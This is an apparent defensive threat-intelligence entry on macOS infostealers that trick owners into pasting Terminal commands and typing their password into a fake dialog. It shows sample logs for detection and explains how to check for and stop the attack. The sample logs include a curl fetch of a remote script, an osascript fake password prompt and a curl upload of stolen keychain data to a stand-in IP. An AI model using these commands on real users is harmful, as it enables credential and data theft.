# macOS

reviewed: 2026-12-27

## mac-password-stealers
title: Mac password stealers
on: macos
category: credential-and-identity
attack: T1056.002, T1555.001, T1204.004
also: Mac infostealer, macOS infostealer, fake password window, ClickFix on a Mac, osascript, hidden answer, dscl authonly
tools: SHub Stealer, MacSync, ClickLock, PamStealer, CrashStealer
links: artefact-macos-keychain, artefact-browser-password-databases, artefact-shell-history, attack-launchagent-and-launchdaemon-persistence
source: Microsoft, fake Mac tools and the stealers behind them | https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/
source: Jamf, PamStealer | https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/
source: The Hacker News, ClickLock | https://thehackernews.com/2026/07/new-clicklock-macos-stealer-kills-apps.html
source: Apple, what Terminal does about a paste | https://support.apple.com/guide/security/terminal-and-script-protections-sece3b202c4b/web
source: Apple, the eslogger command | https://keith.github.io/xcode-man-pages/eslogger.1.html
source: Apple, the dscl command | https://keith.github.io/xcode-man-pages/dscl.1.html
source: Elastic, a rule for password windows | https://github.com/elastic/detection-rules/blob/main/rules/macos/credential_access_promt_for_pwd_via_osascript.toml
source: MITRE ATT&CK, GUI Input Capture | https://attack.mitre.org/techniques/T1056/002/
source: MITRE ATT&CK, Malicious Copy and Paste | https://attack.mitre.org/techniques/T1204/004/

Nobody breaks into the Mac. A window appears that looks like one of Apple's, says that something needs the password, and waits for the owner to type it.

That one password opens the keychain, where the Mac keeps the others. Saved logins, browser cookies and crypto wallets then leave together in a zip file.

### Steps
who: bad = Attacker's server | hands out the script | cloud
who: mac = Mac | runs what it is given | laptop
who: you = Mac's owner | wanted a free app | user

bad > you: "Paste this to install it"
A web page offers an app, or asks you to prove that you are human. Either way, it gives you a line to paste into Terminal.
quiet: The Mac makes no record of a paste. The page is in the browser's history, and the line is usually in the shell's.

you > mac: Run the line
It fetches a script and runs it at once. Gatekeeper, which checks apps that you open, never gets to look at it.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/curl
event.exec.args = curl -fsSL https://files.example/install ! Where the script came from. Look for other Macs that asked for the same address.

mac > you: Show a false password window
It can carry Apple's icon and the owner's real name, and it hides what is typed.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/osascript ! The Mac's own tool for running AppleScript.
event.exec.args = osascript -e display dialog "macOS needs your password" with hidden answer ! "hidden answer" turns the typing into dots.

mac > mac: Try the password
The script tests it on the Mac itself. If it is wrong, the window comes straight back.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/dscl
event.exec.args = dscl . -authonly jo ! This tests a password and does nothing else.
then: PamStealer does the test inside its own program, so there is no dscl to find.

mac > bad: Send it all away
The keychain, the browser's passwords and cookies, and any wallets are zipped up and sent.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/curl
event.exec.args = curl -X POST --data-binary @/tmp/sync_4821/out.zip http://203.0.113.52/ ! A zip file from /tmp, sent to a bare number.

### Check
- Look for osascript with "hidden answer", then dscl with "-authonly" soon after. Finding neither does not clear the Mac.
- Ask what was installed that day, and read the shell's history for a line that was pasted.
- Look for new files in ~/Library/LaunchAgents. ClickLock leaves two there, so that it can ask again at the next sign-in.

### Normal
macOS asks for your password just after you install something or change a setting. Company tools such as Jamf and Intune also make windows with osascript, so learn which scripts yours runs.

### Stop
- Never paste a line into Terminal because a web page told you to. Get apps from the App Store, or from the maker's own site.
- Keep macOS up to date. Since version 26.4 it can warn about a paste, and it blocks one that leads to an address known to be bad.
- If the password was typed, sign out of everything from another device, then change every password that was saved. A stolen cookie works without one.

### Find
Programs as they start | sudo eslogger exec | macOS | command | Live only. Terminal needs Full Disk Access first.
The pasted line | ~/.zsh_history | macOS | path | Terminal opens zsh unless you have changed it.
What it was after | ~/Library/Keychains/login.keychain-db | macOS | path | A copy of this file anywhere else is a bad sign.
